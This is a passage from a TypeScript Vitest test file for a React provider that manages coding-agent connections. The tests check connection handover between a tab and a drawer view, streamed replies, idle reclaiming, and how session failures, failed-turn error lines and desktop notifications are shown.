      await vi.advanceTimersByTimeAsync(0)
    })
  }

  /** The tab, then the drawer over it, both connected and idle. */
  async function openBoth(drawerSession?: number) {
    h.acpFindConnectionForConversation.mockResolvedValue(null)
    const view = render(tree([TAB]))
    await settle()
    const owner = latestAttachHandlers()
    emitAcpEvent(owner, {
      seq: 1,
      connection_id: "spawned-conn",
      type: "status_changed",
      status: "connected",
    })
    h.acpFindConnectionForConversation.mockResolvedValue({
      connection_id: "spawned-conn",
      event_seq: 1,
    })
    view.rerender(tree([TAB, DRAWER], drawerSession))
    await settle()
    const viewer = latestAttachHandlers()
    emitAcpEvent(viewer, {
      seq: 1,
      connection_id: "spawned-conn",
      type: "status_changed",
      status: "connected",
    })
    expect(h.store!.getConnection(DRAWER)?.isViewer).toBe(true)
    return { view, owner, viewer }
  }

  beforeEach(() => {
    vi.useFakeTimers()
    resetConversationRuntimeStore()
  })
  afterEach(() => {
    cleanup()
    vi.useRealTimers()
    resetConversationRuntimeStore()
  })

  it("hands the connection to the view still open when its owner closes", async () => {
    const { view } = await openBoth()

    view.rerender(tree([DRAWER]))
    await settle()
    expect(h.acpDisconnect).not.toHaveBeenCalled()
    expect(h.store!.getConnection(TAB)).toBeUndefined()
    expect(h.attach.mock.results[0]!.value.detach).toHaveBeenCalled()
    expect(h.store!.getConnection(DRAWER)).toMatchObject({
      connectionId: "spawned-conn",
      status: "connected",
      isViewer: false,
    })

    // It owns the agent now, so the last view to close is the one that ends it.
    view.rerender(tree([]))
    await settle()
    expect(h.acpDisconnect).toHaveBeenCalledTimes(1)
    expect(h.acpDisconnect).toHaveBeenCalledWith("spawned-conn", true)
  })

  it("hands over a busy owner's connection once its work settles", async () => {
    const { view, owner, viewer } = await openBoth()
    const both = (envelope: EventEnvelope) => {
      emitAcpEvent(owner, envelope)
      emitAcpEvent(viewer, envelope)
    }
    both({
      seq: 2,
      connection_id: "spawned-conn",
      type: "status_changed",
      status: "prompting",
    })
    view.rerender(tree([DRAWER]))
    both({
      seq: 3,
      connection_id: "spawned-conn",
      type: "turn_complete",
      session_id: "sess-1",
      stop_reason: "end_turn",
    })
    await act(async () => {
      await vi.advanceTimersByTimeAsync(
        CONNECTION_IDLE_TIMEOUT_MS + IDLE_SWEEP_INTERVAL_MS + 1000
      )
    })
    expect(h.acpDisconnect).not.toHaveBeenCalled()
    expect(h.store!.getConnection(TAB)).toBeUndefined()
    expect(h.store!.getConnection(DRAWER)?.isViewer).toBe(false)
  })

  it("streams one reply into the shared session, and keeps it once", async () => {
    const { owner, viewer } = await openBoth()
    const session = () => useConversationRuntimeStore.getState()
    const liveIds = new Set<string>()
    const off = useConversationRuntimeStore.subscribe((state) => {
      const id = state.byConversationId.get(42)?.liveMessage?.id
      if (id) liveIds.add(id)
    })
    const each = (envelope: EventEnvelope) => {
      // One frame per attach stream: each view hears it on its own.
      emitAcpEvent(owner, envelope)
      emitAcpEvent(viewer, envelope)
    }
    each({
      seq: 2,
      connection_id: "spawned-conn",
      type: "status_changed",
      status: "prompting",
    })
    each({
      seq: 3,
      connection_id: "spawned-conn",
      type: "content_delta",
      text: "Hello",
    })
    await act(async () => {
      await vi.advanceTimersByTimeAsync(STREAM_FLUSH_MAX_MS)
    })
    // The last words land with the turn's end still coalescing.
    each({
      seq: 4,
      connection_id: "spawned-conn",
      type: "content_delta",
      text: " world",
    })
    each({
      seq: 5,
      connection_id: "spawned-conn",
      type: "turn_complete",
      session_id: "sess-1",
      stop_reason: "end_turn",
    })
    off()

    expect(liveIds.size).toBe(1)
    const reply = session().byConversationId.get(42)!
    expect(reply.liveMessage).toBeNull()
    expect(reply.localTurns).toHaveLength(1)
    expect(JSON.stringify(reply.localTurns)).toContain("Hello world")
  })

  it("shows the remaining view's reply when the one writing it closes", async () => {
    const { view, owner, viewer } = await openBoth()
    const deliver = (handlers: AttachHandlers, text: string, seq: number) =>
      emitAcpEvent(handlers, {
        seq,
        connection_id: "spawned-conn",
        type: "content_delta",
        text,
      })
    for (const handlers of [owner, viewer]) {
      emitAcpEvent(handlers, {
        seq: 2,
        connection_id: "spawned-conn",
        type: "status_changed",
        status: "prompting",
      })
      deliver(handlers, "Hello", 3)
    }
    // The owner's stream lags; the viewer already has the rest, and the turn
    // then waits on the user, so nothing more arrives.
    deliver(viewer, " world", 4)
    await act(async () => {
      await vi.advanceTimersByTimeAsync(STREAM_FLUSH_MAX_MS)
    })
    view.rerender(tree([DRAWER]))
    await settle()

    expect(
      useConversationRuntimeStore.getState().byConversationId.get(42)
        ?.liveMessage?.content
    ).toEqual([expect.objectContaining({ type: "text", text: "Hello world" })])
  })

  it("does not bring back a finished turn from a view that is behind", async () => {
    const { view, owner, viewer } = await openBoth()
    for (const handlers of [owner, viewer]) {
      emitAcpEvent(handlers, {
        seq: 2,
        connection_id: "spawned-conn",
        type: "status_changed",
        status: "prompting",
      })
      emitAcpEvent(handlers, {
        seq: 3,
        connection_id: "spawned-conn",
        type: "content_delta",
        text: "Hello",
      })
    }
    await act(async () => {
      await vi.advanceTimersByTimeAsync(STREAM_FLUSH_MAX_MS)
    })
    const end: EventEnvelope = {
      seq: 4,
      connection_id: "spawned-conn",
      type: "turn_complete",
      session_id: "sess-1",
      stop_reason: "end_turn",
    }
    // The owner hears the end and closes before the viewer hears it.
    emitAcpEvent(owner, end)
    view.rerender(tree([DRAWER]))
    await settle()
    emitAcpEvent(viewer, end)

    expect(h.store!.getConnection(DRAWER)?.isViewer).toBe(false)
    const reply = useConversationRuntimeStore
      .getState()
      .byConversationId.get(42)
    expect(reply?.liveMessage).toBeNull()
    expect(reply?.localTurns).toHaveLength(1)
  })

  it("keeps streaming into each view's own runtime session", async () => {
    // A conversation started in the drawer keeps its draft session there.
    const DRAFT = -7
    const { owner, viewer } = await openBoth(DRAFT)
    for (const handlers of [owner, viewer]) {
      emitAcpEvent(handlers, {
        seq: 2,
        connection_id: "spawned-conn",
        type: "status_changed",
        status: "prompting",
      })
      emitAcpEvent(handlers, {
        seq: 3,
        connection_id: "spawned-conn",
        type: "content_delta",
        text: "Hello",
      })
    }
    await act(async () => {
      await vi.advanceTimersByTimeAsync(STREAM_FLUSH_MAX_MS)
    })
    const { byConversationId } = useConversationRuntimeStore.getState()
    for (const id of [42, DRAFT]) {
      expect(byConversationId.get(id)?.liveMessage?.content).toEqual([
        expect.objectContaining({ type: "text", text: "Hello" }),
      ])
    }
  })
})

// A view claims the active key while it is the one on screen, and has to give
// the claim back once it is gone for good. A stale active key is touched by the
// keepalive and skipped by the idle sweep, so the busy owner a closed view left
// running would never be reclaimed, even after its work settled.
describe("AcpConnectionsProvider active key across a view's lifetime", () => {
  function Pane({
    contextKey,
    workingDir,
  }: {
    contextKey: string
    workingDir?: string
  }) {
    const { handleFocus } = useConnectionLifecycle({
      contextKey,
      agentType: "claude_code",
      isActive: true,
      workingDir,
      sessionId: "sess-1",
      conversationId: 42,
    })
    return <input aria-label={contextKey} onFocus={handleFocus} />
  }

  function tree(
    panes: { contextKey: string; workingDir?: string; mount?: string }[]
  ) {
    return (
      <AcpConnectionsProvider>
        <TaskProvider>
          <Probe />
          {panes.map(({ mount, ...pane }) => (
            <Pane key={mount ?? pane.contextKey} {...pane} />
          ))}
        </TaskProvider>
      </AcpConnectionsProvider>
    )
  }

  it.each([
    [TAB, "drawer-42"],
    ["drawer-42", TAB],
  ])(
    "keeps %s streaming when %s mounts and takes focus",
    async (first, second) => {
      const owner = { contextKey: first, workingDir: "/tmp/x" }
      h.acpFindConnectionForConversation.mockResolvedValue(null)
      const view = render(tree([owner]))
      await act(async () => {})
      const handlers = startSessionTurn()
      const original = h.store!.getConnection(first)
      expect(original?.status).toBe("prompting")

      h.acpFindConnectionForConversation.mockResolvedValue({
        connection_id: "spawned-conn",
        event_seq: 2,
      })
      view.rerender(tree([owner, { contextKey: second, workingDir: "/tmp/x" }]))
      await act(async () => {})
      expect(h.store!.getActiveKey()).toBe(second)
      expect(h.store!.getConnection(first)).toBe(original)
      expect(h.store!.getConnection(second)?.isViewer).toBe(true)
      expect(h.attach).toHaveBeenLastCalledWith(
        "spawned-conn",
        { sinceSeq: undefined },
        expect.anything()
      )

      await act(async () => {
        view.getByLabelText(second).focus()
        view.getByLabelText(first).focus()
        await h.actions!.connect(second, "claude_code", "/tmp/x", "sess-1", 42)
        await h.actions!.connect(first, "claude_code", "/tmp/x", "sess-1", 42)
      })
      expect(h.acpFindConnectionForConversation).toHaveBeenCalledTimes(2)
      expect(h.attach).toHaveBeenCalledTimes(2)
      expect(h.acpConnect).toHaveBeenCalledTimes(1)
      view.rerender(tree([owner]))
      expect(h.store!.getConnection(second)).toBeUndefined()
      expect(h.attach.mock.results[0]!.value.detach).not.toHaveBeenCalled()
      expect(h.acpDisconnect).not.toHaveBeenCalled()
      emitAcpEvent(handlers, {
        seq: 3,
        connection_id: "spawned-conn",
        type: "turn_complete",
        session_id: "sess-1",
        stop_reason: "end_turn",
      })
      expect(h.store!.getConnection(first)?.status).toBe("connected")
    }
  )

  it("reclaims the busy owner a closed view left running once its work settles", async () => {
    vi.useFakeTimers()
    try {
      h.acpFindConnectionForConversation.mockResolvedValue(null)
      const view = render(tree([{ contextKey: TAB, workingDir: "/tmp/x" }]))
      await act(async () => {
        await vi.advanceTimersByTimeAsync(0)
      })
      expect(h.acpConnect).toHaveBeenCalledTimes(1)
      const handlers = latestAttachHandlers()
      emitAcpEvent(handlers, {
        seq: 1,
        connection_id: "spawned-conn",
        type: "status_changed",
        status: "connected",
      })
      emitAcpEvent(handlers, {
        seq: 2,
        connection_id: "spawned-conn",
        type: "async_task",
        delta: {
          task_id: "call_bg_1",
          spawned: true,
          name: "npm run dev",
          task_type: "shell",
          can_stop: true,
        },
      })
      expect(h.store!.getActiveKey()).toBe(TAB)

      // The tab closes while the terminal runs: the agent is kept, not killed.
      view.rerender(tree([]))
      expect(h.acpDisconnect).not.toHaveBeenCalled()

      emitAcpEvent(handlers, {
        seq: 3,
        connection_id: "spawned-conn",
        type: "async_task",
        delta: { task_id: "call_bg_1", spawned: false, state: "completed" },
      })
      await act(async () => {
        await vi.advanceTimersByTimeAsync(
          CONNECTION_IDLE_TIMEOUT_MS + IDLE_SWEEP_INTERVAL_MS + 1000
        )
      })
      expect(h.acpDisconnect).toHaveBeenCalledWith("spawned-conn", true)
    } finally {
      vi.useRealTimers()
    }
  })

  it("keeps a closed view's parent until its delegated sub-agent reports back", async () => {
    vi.useFakeTimers()
    try {
      h.acpFindConnectionForConversation.mockResolvedValue(null)
      const view = render(tree([{ contextKey: TAB, workingDir: "/tmp/x" }]))
      await act(async () => {
        await vi.advanceTimersByTimeAsync(0)
      })
      const handlers = latestAttachHandlers()
      emitAcpEvent(handlers, {
        seq: 1,
        connection_id: "spawned-conn",
        type: "status_changed",
        status: "connected",
      })
      emitAcpEvent(handlers, {
        seq: 2,
        connection_id: "spawned-conn",
        type: "delegation_child_running",
        child_connection_id: "child-conn",
        running: true,
      })

      view.rerender(tree([]))
      await act(async () => {
        await vi.advanceTimersByTimeAsync(
          CONNECTION_IDLE_TIMEOUT_MS + IDLE_SWEEP_INTERVAL_MS + 1000
        )
      })
      expect(h.acpDisconnect).not.toHaveBeenCalled()

      emitAcpEvent(handlers, {
        seq: 3,
        connection_id: "spawned-conn",
        type: "delegation_child_running",
        child_connection_id: "child-conn",
        running: false,
      })
      await act(async () => {
        await vi.advanceTimersByTimeAsync(
          CONNECTION_IDLE_TIMEOUT_MS + IDLE_SWEEP_INTERVAL_MS + 1000
        )
      })
      expect(h.acpDisconnect).toHaveBeenCalledWith("spawned-conn", true)
    } finally {
      vi.useRealTimers()
    }
  })

  it("leaves a successor's claim alone when an earlier view goes away", async () => {
    const SECOND = "conv-1-claude_code-43"
    const view = render(tree([{ contextKey: TAB }]))
    await act(async () => {})
    expect(h.store!.getActiveKey()).toBe(TAB)

    view.rerender(tree([{ contextKey: TAB }, { contextKey: SECOND }]))
    await act(async () => {})
    expect(h.store!.getActiveKey()).toBe(SECOND)

    view.rerender(tree([{ contextKey: SECOND }]))
    await act(async () => {})
    expect(h.store!.getActiveKey()).toBe(SECOND)

    view.rerender(tree([]))
    await act(async () => {})
    expect(h.store!.getActiveKey()).toBeNull()
  })

  // The desktop/mobile layout swap remounts every view in one commit without
  // moving any, so it is not a transient unmount: the departing view releases,
  // and the arriving view for the same key claims it again after that.
  it("ends with the key claimed when a view is remounted in one commit", async () => {
    const view = render(tree([{ contextKey: TAB, mount: "desktop" }]))
    await act(async () => {})
    expect(h.store!.getActiveKey()).toBe(TAB)

    view.rerender(tree([{ contextKey: TAB, mount: "mobile" }]))
    await act(async () => {})
    expect(h.store!.getActiveKey()).toBe(TAB)
  })
})

// AIR typed session failures: retry warnings must settle ONLY at a clean
// `end_turn` — a cancelled/failed exit did not recover, and a failed turn's
// terminal failure arrives as a `session_failure` event emitted just before
// its `turn_complete` (the record rides the prompt RESPONSE `_meta`; both
// adapters disguise that response as `end_turn`). Settling on any
// leave-prompting transition painted a still-dead connection as a recovered
// warning (2026-08-15 field report).
describe("AcpConnectionsProvider AIR session-failure lifecycle", () => {
  async function connectOwner(): Promise<AttachHandlers> {
    h.acpFindConnectionForConversation.mockResolvedValue(null)
    await mountProvider()
    await act(async () => {
      await h.actions!.connect(TAB, "claude_code", "/tmp/x", "sess-1", 42)
    })
    return latestAttachHandlers()
  }

  function failure(
    id: string,
    revision: number,
    severity: string,
    title: string
  ) {
    return {
      id,
      revision,
      category: "connection",
      severity,
      title,
      actions: ["new_session"],
    }
  }

  it("escalates the response-borne terminal error instead of settling it at the disguised end_turn", async () => {
    const handlers = await connectOwner()
    emitAcpEvent(handlers, {
      seq: 1,
      connection_id: "spawned-conn",
      type: "status_changed",
      status: "prompting",
    })
    emitAcpEvent(handlers, {
      seq: 2,
      connection_id: "spawned-conn",
      type: "session_failure",
      record: failure(
        "t1:error",
        5,
        "warning",
        "Reconnecting to Claude, attempt 5 of 5."
      ),
    })
    // The terminal record rides the prompt response; the backend emits it
    // BEFORE turn_complete as a same-id higher-revision error escalation.
    emitAcpEvent(handlers, {
      seq: 3,
      connection_id: "spawned-conn",
      type: "session_failure",
      record: failure(
        "t1:error",
        6,
        "error",
        "The connection to Claude was lost."
      ),
    })
    emitAcpEvent(handlers, {
      seq: 4,
      connection_id: "spawned-conn",
      type: "turn_complete",
      session_id: "sess-1",
      stop_reason: "end_turn",
    })

    const failures = h.store!.getConnection(TAB)?.sessionFailures
    expect(failures).toHaveLength(1)
    expect(failures?.[0]).toMatchObject({
      id: "t1:error",
      revision: 6,
      severity: "error",
      resolved: false,
    })
  })

  it("tells the OS the disguised end_turn failed, instead of 'finished responding'", async () => {
    const handlers = await connectOwner()
    emitAcpEvent(handlers, {
      seq: 1,
      connection_id: "spawned-conn",
      type: "status_changed",
      status: "prompting",
    })
    emitAcpEvent(handlers, {
      seq: 2,
      connection_id: "spawned-conn",
      type: "session_failure",
      record: failure(
        "t1:error",
        1,
        "error",
        "The connection to Claude was lost."
      ),
    })
    h.notifyDesktop.mockClear()
    emitAcpEvent(handlers, {
      seq: 3,
      connection_id: "spawned-conn",
      type: "turn_complete",
      session_id: "sess-1",
      stop_reason: "end_turn",
    })

    expect(h.notifyDesktop).toHaveBeenCalledTimes(1)
    expect(h.notifyDesktop).toHaveBeenCalledWith("error", expect.anything())
    expect(h.tCalls).toContainEqual([
      "notificationError",
      { agent: "Claude Code", message: "The connection to Claude was lost." },
    ])
  })

  // codex-acp 2.14 rejects the prompt (-32003) with the record in the
  // error's data: the backend sends the record, no `error`, then `rejected`.
  it("tells the OS a rejected turn its record reported failed", async () => {
    const handlers = await connectOwner()
    emitAcpEvent(handlers, {
      seq: 1,
      connection_id: "spawned-conn",
      type: "status_changed",
      status: "prompting",
    })
    emitAcpEvent(handlers, {
      seq: 2,
      connection_id: "spawned-conn",
      type: "session_failure",
      record: {
        ...failure(
          "t1:error",
          1,
          "error",
          "Your API project has reached its spend limit."
        ),
        category: "limit",
        actions: [],
      },
    })
    h.notifyDesktop.mockClear()
    emitAcpEvent(handlers, {
      seq: 3,
      connection_id: "spawned-conn",
      type: "turn_complete",
      session_id: "sess-1",
      stop_reason: "rejected",
    })

    expect(h.notifyDesktop).toHaveBeenCalledTimes(1)
    expect(h.notifyDesktop).toHaveBeenCalledWith("error", expect.anything())
    expect(h.tCalls).toContainEqual([
      "notificationError",
      {
        agent: "Claude Code",
        message: "Your API project has reached its spend limit.",
      },
    ])
  })

  // A rejection without a record told the OS through its own `error`.
  it("adds nothing at a rejected turn with no record", async () => {
    const handlers = await connectOwner()
    emitAcpEvent(handlers, {
      seq: 1,
      connection_id: "spawned-conn",
      type: "status_changed",
      status: "prompting",
    })
    h.notifyDesktop.mockClear()
    emitAcpEvent(handlers, {
      seq: 2,
      connection_id: "spawned-conn",
      type: "turn_complete",
      session_id: "sess-1",
      stop_reason: "rejected",
    })

    expect(h.notifyDesktop).not.toHaveBeenCalled()
  })

  it("notifies 'finished' for a clean turn only — never for a cancelled one", async () => {
    const handlers = await connectOwner()
    const turn = (seq: number, stop_reason: string) => {
      emitAcpEvent(handlers, {
        seq,
        connection_id: "spawned-conn",
        type: "status_changed",
        status: "prompting",
      })
      emitAcpEvent(handlers, {
        seq: seq + 1,
        connection_id: "spawned-conn",
        type: "turn_complete",
        session_id: "sess-1",
        stop_reason,
      })
    }
    h.notifyDesktop.mockClear()
    turn(1, "cancelled")
    expect(h.notifyDesktop).not.toHaveBeenCalled()
    turn(3, "end_turn")
    expect(h.notifyDesktop).toHaveBeenCalledTimes(1)
    expect(h.notifyDesktop).toHaveBeenCalledWith(
      "turn_complete",
      expect.anything()
    )
  })

  it("keeps warnings active across a cancelled exit and settles them only on a clean end_turn", async () => {
    const handlers = await connectOwner()
    emitAcpEvent(handlers, {
      seq: 1,
      connection_id: "spawned-conn",
      type: "status_changed",
      status: "prompting",
    })
    emitAcpEvent(handlers, {
      seq: 2,
      connection_id: "spawned-conn",
      type: "session_failure",
      record: failure(
        "t1:error",
        1,
        "warning",
        "Reconnecting to Claude, attempt 1 of 5."
      ),
    })
    // Cancelled exit: not recovery — the amber strip must survive it.
    emitAcpEvent(handlers, {
      seq: 3,
      connection_id: "spawned-conn",
      type: "turn_complete",
      session_id: "sess-1",
      stop_reason: "cancelled",
    })
    expect(h.store!.getConnection(TAB)?.sessionFailures?.[0]).toMatchObject({
      id: "t1:error",
      resolved: false,
    })

    // A later clean turn end is the recovery evidence that settles it.
    emitAcpEvent(handlers, {
      seq: 4,
      connection_id: "spawned-conn",
      type: "turn_complete",
      session_id: "sess-1",
      stop_reason: "end_turn",
    })
    expect(h.store!.getConnection(TAB)?.sessionFailures?.[0]).toMatchObject({
      id: "t1:error",
      resolved: true,
    })
  })

  // Issue #496: with `end_turn` as the only mid-flight settle point, a long
  // turn that reconnected N times stacked N permanent amber strips under the
  // composer. Turn PROGRESS settles the incident — codex's own
  // `completeRetryIncidentOnTurnProgress`.
  it("settles retry incidents as soon as the turn produces output again", async () => {
    const handlers = await connectOwner()
    const categorized = (id: string, category: string, severity: string) => ({
      id,
      revision: 1,
      category,
      severity,
      title: `${id} title`,
      actions: [],
    })
    const failuresNow = () => {
      const table = h.store!.getConnection(TAB)?.sessionFailures ?? []
      return Object.fromEntries(table.map((f) => [f.id, f.resolved]))
    }

    emitAcpEvent(handlers, {
      seq: 1,
      connection_id: "spawned-conn",
      type: "status_changed",
      status: "prompting",
    })
    for (const [i, rec] of [
      categorized("i1", "connection", "warning"),
      categorized("i2", "service", "warning"),
      // Informational, not an incident: codex config/skill-budget notices and
      // claude advisories both land on category "unknown". Progress must leave
      // them readable.
      categorized("notice", "unknown", "warning"),
      categorized("err", "connection", "error"),
    ].entries()) {
      emitAcpEvent(handlers, {
        seq: 2 + i,
        connection_id: "spawned-conn",
        type: "session_failure",
        record: rec,
      })
    }
    expect(failuresNow()).toEqual({
      i1: false,
      i2: false,
      notice: false,
      err: false,
    })

    emitAcpEvent(handlers, {
      seq: 10,
      connection_id: "spawned-conn",
      type: "content_delta",
      text: "back online",
    })
    expect(failuresNow()).toEqual({
      i1: true,
      i2: true,
      notice: false,
      err: false,
    })

    // A local tool call ADVANCING proves nothing about the upstream, so
    // `tool_call_update` deliberately does not settle.
    emitAcpEvent(handlers, {
      seq: 11,
      connection_id: "spawned-conn",
      type: "session_failure",
      record: categorized("i3", "limit", "warning"),
    })
    emitAcpEvent(handlers, {
      seq: 12,
      connection_id: "spawned-conn",
      type: "tool_call_update",
      tool_call_id: "call_1",
      title: "Bash",
      status: "in_progress",
      content: null,
      raw_input: null,
      raw_output: null,
    })
    expect(failuresNow().i3).toBe(false)

    // A NEW tool call is model output, so it does.
    emitAcpEvent(handlers, {
      seq: 13,
      connection_id: "spawned-conn",
      type: "tool_call",
      tool_call_id: "call_2",
      title: "Read",
      kind: "read",
      status: "pending",
      content: null,
      raw_input: null,
      raw_output: null,
    })
    expect(failuresNow().i3).toBe(true)

    // The notice still waits for the clean boundary; the error outlives it.
    emitAcpEvent(handlers, {
      seq: 14,
      connection_id: "spawned-conn",
      type: "turn_complete",
      session_id: "sess-1",
      stop_reason: "end_turn",
    })
    expect(failuresNow()).toMatchObject({ notice: true, err: false })
  })
})

// AIR async tasks: Claude's background shells / workflows / monitors. The wire
// carries PARTIAL deltas keyed by task id, so the reducer owns a merge that has
// to match `SessionState::apply_event` — including its refusal to invent a row
// for a task it never saw announced.
// A failed turn closes on one muted line in the transcript, live as on reload
// (where the parsers read the agent's own record of the failure). Live, it is
// a `turn_error` block the reducer appends to the turn's message: the
// adapter's terminal record, a prompt the agent rejected, or codeg's verdict
// that the turn failed — never a turn that merely ended early with output.
describe("AcpConnectionsProvider failed-turn line", () => {
  async function promptingOwner(): Promise<AttachHandlers> {
    h.acpFindConnectionForConversation.mockResolvedValue(null)
    await mountProvider()
    await act(async () => {
      await h.actions!.connect(TAB, "claude_code", "/tmp/x", "sess-1", 42)
    })
    const handlers = latestAttachHandlers()
    emitAcpEvent(handlers, {
      seq: 1,
      connection_id: "spawned-conn",
      type: "status_changed",
      status: "prompting",
    })
    return handlers
  }

  function failureRecord(revision: number, severity: string, title: string) {
    return {
      id: "t1:error",
      revision,
      category: "service",
      severity,
      title,
      actions: ["retry"],
    }
  }

  function lineOf(): unknown {
    return h
      .store!.getConnection(TAB)
      ?.liveMessage?.content.filter((block) => block.type === "turn_error")
  }

  it("closes the turn on the adapter's terminal record, not on its retries", async () => {
    const handlers = await promptingOwner()
    emitAcpEvent(handlers, {
      seq: 2,
      connection_id: "spawned-conn",
      type: "session_failure",
      record: failureRecord(1, "warning", "Reconnecting… 1/5"),
    })
    expect(lineOf()).toEqual([])

    emitAcpEvent(handlers, {
      seq: 3,
      connection_id: "spawned-conn",
      type: "session_failure",
      record: failureRecord(
        2,
        "error",
        "API Error: 503 No available accounts."
      ),
    })
    expect(lineOf()).toEqual([
      {
        type: "turn_error",
        message: "API Error: 503 No available accounts.",
        fromAgent: true,
      },
    ])
    const content = h.store!.getConnection(TAB)!.liveMessage!.content
    expect(content[content.length - 1]?.type).toBe("turn_error")
  })

  it("lands text still queued for the stream before the line", async () => {
    const handlers = await promptingOwner()
    emitAcpEvent(handlers, {
      seq: 2,
      connection_id: "spawned-conn",
      type: "content_delta",
      text: "looking",
    })
    emitAcpEvent(handlers, {
      seq: 3,
      connection_id: "spawned-conn",
      type: "session_failure",
      record: failureRecord(1, "error", "API Error: 503"),
    })
    expect(h.store!.getConnection(TAB)!.liveMessage!.content).toEqual([
      { type: "text", text: "looking" },
      { type: "turn_error", message: "API Error: 503", fromAgent: true },
    ])
  })

  // Antigravity tells a dead executor as an ordinary reply chunk (fused onto
  // whatever the model said first, maybe followed by a citation notice); the
  // backend reads the typed record off its trajectory and marks it
  // `echoed_in_reply`. The line takes those words' place, as on reload.
  it("takes the place of the account the reply already streamed", async () => {
    const handlers = await promptingOwner()
    const account = "Your current account is not eligible."
    emitAcpEvent(handlers, {
      seq: 2,
      connection_id: "spawned-conn",
      type: "content_delta",
      text: `Let me look first.${account}`,
    })
    emitAcpEvent(handlers, {
      seq: 3,
      connection_id: "spawned-conn",
      type: "content_delta",
      text: "\n\nSources: x",
    })
    emitAcpEvent(handlers, {
      seq: 4,
      connection_id: "spawned-conn",
      type: "session_failure",
      record: { ...failureRecord(1, "error", account), echoed_in_reply: true },
    })
    expect(h.store!.getConnection(TAB)!.liveMessage!.content).toEqual([
      { type: "text", text: "Let me look first.\n\nSources: x" },
      { type: "turn_error", message: account, fromAgent: true },
    ])
  })

  it("leaves no reply behind when the account was all the turn said", async () => {
    const handlers = await promptingOwner()
    const account = "Usage Limit Reached\n\nYou have reached your quota."
    emitAcpEvent(handlers, {
      seq: 2,
      connection_id: "spawned-conn",
      type: "content_delta",
      text: account,
    })
    emitAcpEvent(handlers, {
      seq: 3,
      connection_id: "spawned-conn",
      type: "session_failure",
      record: { ...failureRecord(1, "error", account), echoed_in_reply: true },
    })
    expect(h.store!.getConnection(TAB)!.liveMessage!.content).toEqual([
      { type: "turn_error", message: account, fromAgent: true },
    ])
  })

  // `agy acp` streams the raw executor error behind a mark, not the words the
  // line shows.
  it("takes the place of an account streamed in other words", async () => {
    const handlers = await promptingOwner()
    const account = "Requested entity was not found."
    const raw = `⚠ agent executor error: Error 404, Message: ${account}, Status: NOT_FOUND, Details: []`
    emitAcpEvent(handlers, {
      seq: 2,
      connection_id: "spawned-conn",
      type: "content_delta",
      text: `Let me look first.\n${raw}\n`,
    })
    emitAcpEvent(handlers, {
      seq: 3,
      connection_id: "spawned-conn",
      type: "session_failure",
      record: {
        ...failureRecord(1, "error", account),
        echoed_in_reply: true,
        echoed_text: raw,
      },
    })
    expect(h.store!.getConnection(TAB)!.liveMessage!.content).toEqual([
      { type: "text", text: "Let me look first." },
      { type: "turn_error", message: account, fromAgent: true },
    ])
  })

  // An AIR adapter's own record carries no such mark: prose that happens to
  // say the same words is the model's, and stays.
  it("keeps reply text an unmarked record merely repeats", async () => {
    const handlers = await promptingOwner()
    emitAcpEvent(handlers, {
      seq: 2,
      connection_id: "spawned-conn",
      type: "content_delta",
      text: "Set the banner to: The connection was lost.",
    })
    emitAcpEvent(handlers, {
      seq: 3,
      connection_id: "spawned-conn",
      type: "session_failure",
      record: failureRecord(1, "error", "The connection was lost."),
    })
    expect(h.store!.getConnection(TAB)!.liveMessage!.content).toEqual([
      { type: "text", text: "Set the banner to: The connection was lost." },
      {
        type: "turn_error",
        message: "The connection was lost.",
        fromAgent: true,
      },
    ])
  })

  it("keeps the agent's own words over codeg's verdict, whichever comes first", async () => {
    const handlers = await promptingOwner()
    emitAcpEvent(handlers, {
      seq: 2,
      connection_id: "spawned-conn",
      type: "error",
      message: "ended the turn without producing any response.",
      agent_type: "claude_code",
      code: "turn_failed_empty",
    })
    // codeg's verdict, in its localized wording (this harness's `t` echoes
    // the key).
    expect(lineOf()).toEqual([
      {
        type: "turn_error",
        message: "backendErrors.turnFailedEmpty",
        fromAgent: false,
      },
    ])

    emitAcpEvent(handlers, {
      seq: 3,
      connection_id: "spawned-conn",
      type: "session_failure",
      record: failureRecord(1, "error", "Upstream exploded"),
    })
    emitAcpEvent(handlers, {
      seq: 4,
      connection_id: "spawned-conn",
      type: "error",
      message: "needs you to sign in again.",
      agent_type: "claude_code",
      code: "turn_failed_auth_required",
    })
    expect(lineOf()).toEqual([
      { type: "turn_error", message: "Upstream exploded", fromAgent: true },
    ])
  })

  // codex-acp 2.7.0 (#767) tells a hook that blocked the prompt as a warning
  // notice, and the turn then ends with no reply. codeg's verdict restates
  // that notice (`turn_failed_empty_hook`, its text as the message): the
  // line is the agent's account, and the one notification is the notice's,
  // taken over by the verdict rather than told a second time.
  it("closes an empty turn a hook stopped on the agent's words, in one notification", async () => {
    const handlers = await promptingOwner()
    h.toastWarning.mockClear()
    h.toastError.mockClear()
    h.recordAlert.mockClear()
    h.notifyDesktop.mockClear()
    emitAcpEvent(handlers, {
      seq: 2,
      connection_id: "spawned-conn",
      type: "session_notice",
      notice: {
        severity: "warning",
        title: "UserPromptSubmit hook blocked the prompt",
        description: "blocked by probe policy",
      },
    })
    const noticeKey =
      "acp-notice:spawned-conn:warning:UserPromptSubmit hook blocked the prompt"
    expect(h.toastWarning).toHaveBeenCalledWith(
      "noticeTitle",
      expect.objectContaining({ id: noticeKey })
    )

    const agentWords =
      "UserPromptSubmit hook blocked the prompt: blocked by probe policy"
    emitAcpEvent(handlers, {
      seq: 3,
      connection_id: "spawned-conn",
      type: "error",
      message: agentWords,
      agent_type: "codex",
      code: "turn_failed_empty_hook",
    })
    expect(lineOf()).toEqual([
      { type: "turn_error", message: agentWords, fromAgent: true },
    ])
    // The session's standing error is the localized line alone.
    expect(h.store!.getConnection(TAB)!.error).toBe(
      "backendErrors.turnFailedEmptyHook"
    )
    // Same key: the warning's toast and list entry become the error.
    expect(h.toastError).toHaveBeenCalledWith(
      "backendErrors.turnFailedEmptyHook",
      expect.objectContaining({ id: noticeKey, description: agentWords })
    )
    const keys = h.recordAlert.mock.calls.map(([alert]) => alert.key)
    expect(new Set(keys)).toEqual(new Set([noticeKey]))
    // The OS notification never carries the agent's (the hook's) words.
    expect(JSON.stringify(h.notifyDesktop.mock.calls)).not.toContain(
      "blocked by probe policy"
    )
  })

  it("leaves a notice that did not explain the empty turn alone", async () => {
    const handlers = await promptingOwner()
    h.toastError.mockClear()
    emitAcpEvent(handlers, {
      seq: 2,
      connection_id: "spawned-conn",
      type: "session_notice",
      notice: { severity: "warning", title: "Fast mode turned off" },
    })
    emitAcpEvent(handlers, {
      seq: 3,
      connection_id: "spawned-conn",
      type: "error",
      message: "PreToolUse hook blocked the tool call",
      agent_type: "codex",
